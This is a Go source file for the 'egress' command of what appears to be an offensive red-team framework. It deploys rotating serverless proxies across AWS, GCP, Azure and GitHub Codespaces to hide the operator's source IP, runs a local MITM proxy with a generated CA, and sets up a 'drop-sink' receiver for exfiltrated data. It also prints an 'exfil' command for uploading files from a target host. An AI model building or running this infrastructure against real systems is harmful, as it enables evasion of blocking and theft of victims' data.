package main

import (
	"context"
	"fmt"
	"os"
	"sort"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/egress"
	"internal/sync-mesh/pkg/tui"
)

// Operator-local egress-rotator command (fireprox/tmt-style). Provisions serverless
// reverse proxies across regions of the operator's OWN attack cloud (AWS API Gateway /
// Lambda, GCP Cloud Run, Azure Container Apps) and runs a local rotating MITM proxy so
// pentest tools egress from the cloud's IP pool. Purely operator-side — nothing is sent
// to any peer.
//
// Secrets never ride argv: AWS credentials come from $RD_AWS_ACCESS_KEY_ID /
// $RD_AWS_SECRET_ACCESS_KEY (+ optional $RD_AWS_SESSION_TOKEN); GCP takes a
// service-account key file path (--key); Azure's client secret comes from $RD_AZURE_SECRET.

const (
	envAzureSecret  = "RD_AZURE_SECRET"
	envGCPKey       = "RD_GCP_KEY"
	envAWSAccessKey = "RD_AWS_ACCESS_KEY_ID"
	envAWSSecretKey = "RD_AWS_SECRET_ACCESS_KEY"
	envAWSSession   = "RD_AWS_SESSION_TOKEN"
	envGitHubToken  = "RD_GITHUB_TOKEN"
	// drop-sink S3 store credentials (fall back to the AWS keys above if unset).
	envDropAccessKey = "RD_DROP_ACCESS_KEY_ID"
	envDropSecretKey = "RD_DROP_SECRET_ACCESS_KEY"
)

// egressRun holds the lifecycle of the locally-running rotating proxy.
var egressRun = struct {
	mu     sync.Mutex
	proxy  *egress.Proxy
	cancel context.CancelFunc
	ca     *egress.CA
	addr   string
}{}

func runEgress(args []string) {
	if len(args) == 0 {
		egressUsage()
		return
	}
	sub, rest := args[0], args[1:]
	switch sub {
	case "deploy":
		egressDeploy(rest)
	case "list", "ls":
		egressList()
	case "destroy", "rm":
		egressDestroy(rest)
	case "up", "run":
		egressUp(rest)
	case "down", "stop":
		egressDown()
	case "ca":
		egressCACmd(rest)
	case "gaps":
		egressGaps()
	default:
		egressUsage()
	}
}

func egressUsage() {
	fmt.Printf("\n  %sEgress rotator%s %s(operator-side; fireprox/tmt-style)%s\n", tui.Bold+tui.BrightWhite, tui.Reset, tui.Gray, tui.Reset)
	fmt.Printf("  %s  --provider aws|gcp|azure|codespaces --backend jump-host|proxy-per-region|drop-sink --regions r1,r2 [--target URL]\n", tui.Cmd("deploy"))
	fmt.Printf("           [--image REF] [--prefix P]  aws: creds via env (+ jump-host/drop-sink: --image ECR, opt --role-arn)\n")
	fmt.Printf("           gcp: --key <sa.json|-env>  azure: --tenant --client-id --subscription\n")
	fmt.Printf("           codespaces: --repo owner/name [--regions <geo,...>] [--machine T]  (SOCKS5 via ephemeral GitHub Codespace; needs gh CLI)\n")
	fmt.Printf("           drop-sink (exfil receiver): --drop-store s3|disk [--drop-bucket B --drop-region R --drop-endpoint URL --drop-prefix P]; S3 creds via $%s/$%s (or reuse AWS keys)\n", envDropAccessKey, envDropSecretKey)
	fmt.Printf("  %s    show the local endpoint ledger\n", tui.Cmd("list"))
	fmt.Printf("  %s      --listen 127.0.0.1:8080 [--policy roundrobin|random|sticky]   start the local rotating proxy\n", tui.Cmd("up"))
	fmt.Printf("  %s    stop the local rotating proxy\n", tui.Cmd("down"))
	fmt.Printf("  %s      [--out path]   print/save the MITM CA to trust in your tools\n", tui.Cmd("ca"))
	fmt.Printf("  %s --provider aws|gcp|azure|codespaces [--all | <id>...] (+ same creds as deploy)\n", tui.Cmd("destroy"))
	fmt.Printf("  %s    honest limitations of the technique\n\n", tui.Cmd("gaps"))
	fmt.Printf("  %sSecrets never on argv: AWS via $%s/$%s; GCP --key is a file path; Azure client secret via $%s; GitHub PAT via $%s.%s\n\n", tui.Gray, envAWSAccessKey, envAWSSecretKey, envAzureSecret, envGitHubToken, tui.Reset)
}

// flags parses "--k v", "--k=v" and bare "--flag" tokens; returns the flag map and
// leftover positionals.
func egressFlags(args []string) (map[string]string, []string) {
	f := map[string]string{}
	var pos []string
	for i := 0; i < len(args); i++ {
		a := args[i]
		if strings.HasPrefix(a, "--") {
			k := strings.TrimPrefix(a, "--")
			if eq := strings.IndexByte(k, '='); eq >= 0 {
				f[k[:eq]] = k[eq+1:]
				continue
			}
			// value is the next token unless it's another flag / absent
			if i+1 < len(args) && !strings.HasPrefix(args[i+1], "--") {
				f[k] = args[i+1]
				i++
			} else {
				f[k] = "" // bare flag
			}
			continue
		}
		pos = append(pos, a)
	}
	return f, pos
}

func egressLedger() (*egress.Ledger, error) {
	path, err := egress.DefaultLedgerPath()
	if err != nil {
		return nil, err
	}
	return egress.OpenLedger(path)
}

// buildProvider constructs a Provider from the parsed flags for deploy/destroy.
func buildProvider(f map[string]string) (egress.Provider, error) {
	switch f["provider"] {
	case "aws":
		accessKey := os.Getenv(envAWSAccessKey)
		secretKey := os.Getenv(envAWSSecretKey)
		if accessKey == "" || secretKey == "" {
			return nil, fmt.Errorf("$%s and $%s must be set (AWS credentials; never pass secrets on argv)", envAWSAccessKey, envAWSSecretKey)
		}
		return egress.NewAWSProvider(egress.AWSOptions{
			AccessKeyID:     accessKey,
			SecretAccessKey: secretKey,
			SessionToken:    os.Getenv(envAWSSession),
			Image:           f["image"],    // ECR ref; required only for jump-host
			RoleARN:         f["role-arn"], // optional; jump-host creates a role if empty
		})
	case "gcp":
		key := f["key"]
		if key == "" {
			return nil, fmt.Errorf("gcp: --key <service-account.json> (or --key -env for $%s) required", envGCPKey)
		}
		var keyJSON []byte
		if key == "-env" {
			v := os.Getenv(envGCPKey)
			if v == "" {
				return nil, fmt.Errorf("$%s not set (needed for --key -env)", envGCPKey)
			}
			keyJSON = []byte(v)
		} else {
			b, err := os.ReadFile(key)
			if err != nil {
				return nil, fmt.Errorf("read gcp key: %w", err)
			}
			keyJSON = b
		}
		return egress.NewGCPProvider(egress.GCPOptions{KeyJSON: keyJSON, Project: f["project"], Image: f["image"]})
	case "azure":
		secret := os.Getenv(envAzureSecret)
		if secret == "" {
			return nil, fmt.Errorf("$%s not set (Azure client secret; never pass secrets on argv)", envAzureSecret)
		}
		return egress.NewAzureProvider(egress.AzureOptions{
			TenantID:       f["tenant"],
			ClientID:       f["client-id"],
			ClientSecret:   secret,
			SubscriptionID: f["subscription"],
			ResourceGroup:  f["resource-group"],
			Image:          f["image"],
		})
	case "codespaces", "github":
		token := os.Getenv(envGitHubToken)
		if token == "" {
			return nil, fmt.Errorf("$%s not set (GitHub PAT with 'codespace' scope; never pass secrets on argv)", envGitHubToken)
		}
		if f["repo"] == "" {
			return nil, fmt.Errorf("codespaces: --repo owner/name required (the repo codespaces are created from)")
		}
		return egress.NewCodespacesProvider(egress.CodespacesOptions{
			Token:   token,
			Repo:    f["repo"],
			Machine: f["machine"],
		})
	default:
		return nil, fmt.Errorf("--provider must be aws, gcp, azure or codespaces")
	}
}

// buildDropStore assembles the drop-sink storage config from flags + env. S3
// credentials are read from the environment ONLY (never argv): the dedicated
// $RD_DROP_* keys if set, otherwise the AWS keys already used for provisioning.
func buildDropStore(f map[string]string) (egress.DropStoreOpts, error) {
	kind := f["drop-store"]
	if kind == "" {
		// Default to s3 when a bucket is given, otherwise disk.
		if f["drop-bucket"] != "" {
			kind = "s3"
		} else {
			kind = "disk"
		}
	}
	ds := egress.DropStoreOpts{
		Kind:     kind,
		Prefix:   f["drop-prefix"],
		Bucket:   f["drop-bucket"],
		Region:   f["drop-region"],
		Endpoint: f["drop-endpoint"],
	}
	switch kind {
	case "disk":
		// Nothing else required; the function writes to its local disk (ephemeral
		// on true serverless — see 'egress gaps').
	case "s3":
		if ds.Bucket == "" {
			return ds, fmt.Errorf("drop-sink s3 store: --drop-bucket required")
		}
		ds.AccessKey = firstNonEmptyEnv(envDropAccessKey, envAWSAccessKey)
		ds.SecretKey = firstNonEmptyEnv(envDropSecretKey, envAWSSecretKey)
		if ds.AccessKey == "" || ds.SecretKey == "" {
			return ds, fmt.Errorf("drop-sink s3 store: set $%s/$%s (or reuse $%s/$%s); never pass keys on argv",
				envDropAccessKey, envDropSecretKey, envAWSAccessKey, envAWSSecretKey)
		}
	default:
		return ds, fmt.Errorf("--drop-store must be disk or s3")
	}
	return ds, nil
}

func firstNonEmptyEnv(keys ...string) string {
	for _, k := range keys {
		if v := os.Getenv(k); v != "" {
			return v
		}
	}
	return ""
}

func egressDeploy(args []string) {
	f, _ := egressFlags(args)
	isCodespaces := f["provider"] == "codespaces" || f["provider"] == "github"

	var backend egress.Backend
	var regions []string
	if isCodespaces {
		// Codespaces are a local SOCKS5 tunnel, not a deployed HTTP proxy: the
		// backend is forced and --regions are GitHub geos (optional, defaults below).
		backend = egress.BackendSOCKS5
		regions = splitCSV(f["regions"])
		if len(regions) == 0 {
			regions = []string{"EuropeWest"}
		}
	} else {
		backend = egress.Backend(f["backend"])
		if !backend.Valid() || backend == egress.BackendSOCKS5 {
			fmt.Println(tui.Err("--backend must be jump-host, proxy-per-region or drop-sink"))
			return
		}
		if f["regions"] == "" {
			fmt.Println(tui.Err("--regions r1,r2,... required"))
			return
		}
		regions = splitCSV(f["regions"])
	}
	prov, err := buildProvider(f)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	opts := egress.DeployOpts{
		Backend: backend,
		Regions: regions,
		Target:  f["target"],
		Prefix:  f["prefix"],
		Secret:  f["secret"], // usually empty -> auto-generated
	}
	if backend == egress.BackendDropSink {
		ds, err := buildDropStore(f)
		if err != nil {
			fmt.Println(tui.Err(err.Error()))
			return
		}
		opts.DropStore = ds
	}
	fmt.Printf("  %sProvisioning %d %s proxy(ies) in %s…%s\n", tui.Gray, len(regions), prov.Name(), strings.Join(regions, ", "), tui.Reset)
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()
	eps, derr := prov.Deploy(ctx, opts)
	// Ledger whatever came up, even on partial failure.
	if len(eps) > 0 {
		if led, lerr := egressLedger(); lerr == nil {
			if aerr := led.Add(eps...); aerr != nil {
				fmt.Println(tui.Warn("ledger add: " + aerr.Error()))
			}
		}
		hotSwapProxyFromLedger()
	}
	if derr != nil {
		fmt.Println(tui.Warn(derr.Error()))
	}
	if len(eps) == 0 {
		fmt.Println(tui.Err("no endpoints deployed"))
		return
	}
	fmt.Printf("\n  %s✓ %d endpoint(s) deployed%s\n", tui.Bold+tui.BrightGreen, len(eps), tui.Reset)
	printEndpoints(eps)
	if backend == egress.BackendDropSink {
		printDropSinkHint(eps)
		return
	}
	fmt.Printf("\n  Start the local proxy:  %s\n\n", tui.Cmd("egress up --listen 127.0.0.1:8080"))
}

// printDropSinkHint shows the operator the drop URL(s) + the per-deploy upload
// secret ONCE, so they can point `exfil` / the httpdrop BOF at it. The secret is
// printed to the operator's terminal only — it is never written to the audit log.
func printDropSinkHint(eps []egress.Endpoint) {
	secret := ""
	for _, e := range eps {
		if e.Secret != "" {
			secret = e.Secret
			break
		}
	}
	fmt.Printf("\n  %sExfil drop-sink ready.%s Upload from a target with:\n", tui.Bold+tui.BrightWhite, tui.Reset)
	url := eps[0].URL
	fmt.Printf("    %s\n", tui.Cmd("exfil "+url+" <target-file> --secret <SECRET>"))
	if secret != "" {
		fmt.Printf("\n  %s⚠ upload secret (shown once, not logged — save it):%s %s%s%s\n",
			tui.Yellow, tui.Reset, tui.Bold, secret, tui.Reset)
	}
	fmt.Printf("  %sBodies are stored as-is; `exfil` seals with the engagement PSK by default (ciphertext at rest).%s\n\n", tui.Gray, tui.Reset)
}

func egressList() {
	led, err := egressLedger()
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	eps, err := led.All()
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	if len(eps) == 0 {
		fmt.Println(tui.Gray + "  (no endpoints in ledger)" + tui.Reset)
		return
	}
	printEndpoints(eps)
	egressRun.mu.Lock()
	running := egressRun.proxy != nil
	addr := egressRun.addr
	egressRun.mu.Unlock()
	if running {
		fmt.Printf("\n  %s● local proxy running on %s%s\n", tui.BrightGreen, addr, tui.Reset)
	}
}

func egressDestroy(args []string) {
	f, pos := egressFlags(args)
	prov, err := buildProvider(f)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	led, err := egressLedger()
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	var ids []string
	if _, all := f["all"]; all {
		eps, _ := led.ByProvider(prov.Name())
		for _, e := range eps {
			ids = append(ids, e.ID)
		}
	} else {
		ids = pos
	}
	if len(ids) == 0 {
		fmt.Println(tui.Err("nothing to destroy (pass ids or --all)"))
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	if err := prov.Destroy(ctx, ids); err != nil {
		fmt.Println(tui.Warn("destroy: " + err.Error()))
	}
	if err := led.Remove(ids...); err != nil {
		fmt.Println(tui.Warn("ledger remove: " + err.Error()))
	}
	hotSwapProxyFromLedger()
	fmt.Printf("  %s✓ removed %d endpoint(s)%s\n", tui.BrightGreen, len(ids), tui.Reset)
}

func egressUp(args []string) {
	f, _ := egressFlags(args)
	addr := f["listen"]
	if addr == "" {
		addr = "127.0.0.1:8080"
	}
	policy := egress.RoundRobin
	switch f["policy"] {
	case "random":
		policy = egress.Random
	case "sticky":
		policy = egress.StickyHost
	case "", "roundrobin", "rr":
		policy = egress.RoundRobin
	default:
		fmt.Println(tui.Err("--policy must be roundrobin|random|sticky"))
		return
	}
	led, err := egressLedger()
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	eps, err := led.All()
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	if len(eps) == 0 {
		fmt.Println(tui.Err("no endpoints in ledger — run 'egress deploy' first"))
		return
	}

	egressRun.mu.Lock()
	if egressRun.proxy != nil {
		egressRun.mu.Unlock()
		fmt.Println(tui.Warn("proxy already running on " + egressRun.addr + " — 'egress down' first"))
		return
	}
	ca := egressRun.ca
	egressRun.mu.Unlock()
	if ca == nil {
		ca, err = egress.NewCA()
		if err != nil {
			fmt.Println(tui.Err("mitm ca: " + err.Error()))
			return
		}
	}
	proxy, err := egress.NewProxy(egress.ProxyOptions{CA: ca, Endpoints: eps, Policy: policy})
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	proxy.Logf = func(format string, a ...any) {} // quiet by default
	ctx, cancel := context.WithCancel(context.Background())
	errc := make(chan error, 1)
	go func() { errc <- proxy.ListenAndServe(ctx, addr) }()
	// Give ListenAndServe a beat to bind and surface an immediate error.
	select {
	case err := <-errc:
		cancel()
		fmt.Println(tui.Err("listen: " + err.Error()))
		return
	case <-time.After(150 * time.Millisecond):
	}

	egressRun.mu.Lock()
	egressRun.proxy = proxy
	egressRun.cancel = cancel
	egressRun.ca = ca
	egressRun.addr = addr
	egressRun.mu.Unlock()

	fmt.Printf("\n  %s● egress proxy on %s%s %s(%d endpoints, %s)%s\n", tui.Bold+tui.BrightGreen, addr, tui.Reset, tui.Gray, len(eps), f["policy"], tui.Reset)
	fmt.Printf("  Point tools at it, e.g.  %s\n", tui.Cmd("HTTPS_PROXY=http://"+addr+" curl https://target"))
	fmt.Printf("  Trust the MITM CA:       %s\n\n", tui.Cmd("egress ca --out /tmp/egress-ca.pem"))
}

func egressDown() {
	egressRun.mu.Lock()
	defer egressRun.mu.Unlock()
	if egressRun.proxy == nil {
		fmt.Println(tui.Gray + "  (no proxy running)" + tui.Reset)
		return
	}
	egressRun.cancel()
	egressRun.proxy = nil
	egressRun.cancel = nil
	fmt.Printf("  %s✓ egress proxy stopped%s %s(CA retained for the session)%s\n", tui.BrightGreen, tui.Reset, tui.Gray, tui.Reset)
}

func egressCACmd(args []string) {
	f, _ := egressFlags(args)
	egressRun.mu.Lock()
	ca := egressRun.ca
	egressRun.mu.Unlock()
	if ca == nil {
		var err error
		ca, err = egress.NewCA()
		if err != nil {
			fmt.Println(tui.Err("mitm ca: " + err.Error()))
			return
		}
		egressRun.mu.Lock()
		egressRun.ca = ca
		egressRun.mu.Unlock()
	}
	pem := ca.CertPEM()
	if out := f["out"]; out != "" {
		if err := os.WriteFile(out, pem, 0o644); err != nil {
			fmt.Println(tui.Err("write: " + err.Error()))
			return
		}
		fmt.Printf("  %s✓ MITM CA written to %s%s\n", tui.BrightGreen, out, tui.Reset)
		return
	}
	fmt.Printf("\n%s\n", pem)
}

func egressGaps() {
	fmt.Printf("\n  %sEgress rotator — honest limitations%s\n", tui.Bold+tui.BrightWhite, tui.Reset)
	for _, g := range egress.RestGaps() {
		fmt.Printf("  %s•%s %s\n", tui.Yellow, tui.Reset, g)
	}
	fmt.Println()
}

// hotSwapProxyFromLedger refreshes a running proxy's pool after deploy/destroy.
func hotSwapProxyFromLedger() {
	egressRun.mu.Lock()
	p := egressRun.proxy
	egressRun.mu.Unlock()
	if p == nil {
		return
	}
	if led, err := egressLedger(); err == nil {
		if eps, err := led.All(); err == nil {
			p.SetEndpoints(eps)
		}
	}
}

func printEndpoints(eps []egress.Endpoint) {
	sort.Slice(eps, func(i, j int) bool {
		if eps[i].Provider != eps[j].Provider {
			return eps[i].Provider < eps[j].Provider
		}
		return eps[i].Region < eps[j].Region
	})
	fmt.Printf("\n  %-7s %-16s %-18s %s\n", "PROV", "REGION", "BACKEND", "URL")
	for _, e := range eps {
		fmt.Printf("  %-7s %-16s %-18s %s\n", e.Provider, e.Region, e.Backend, e.URL)
	}
}

func splitCSV(s string) []string {
	var out []string
	for _, p := range strings.Split(s, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}
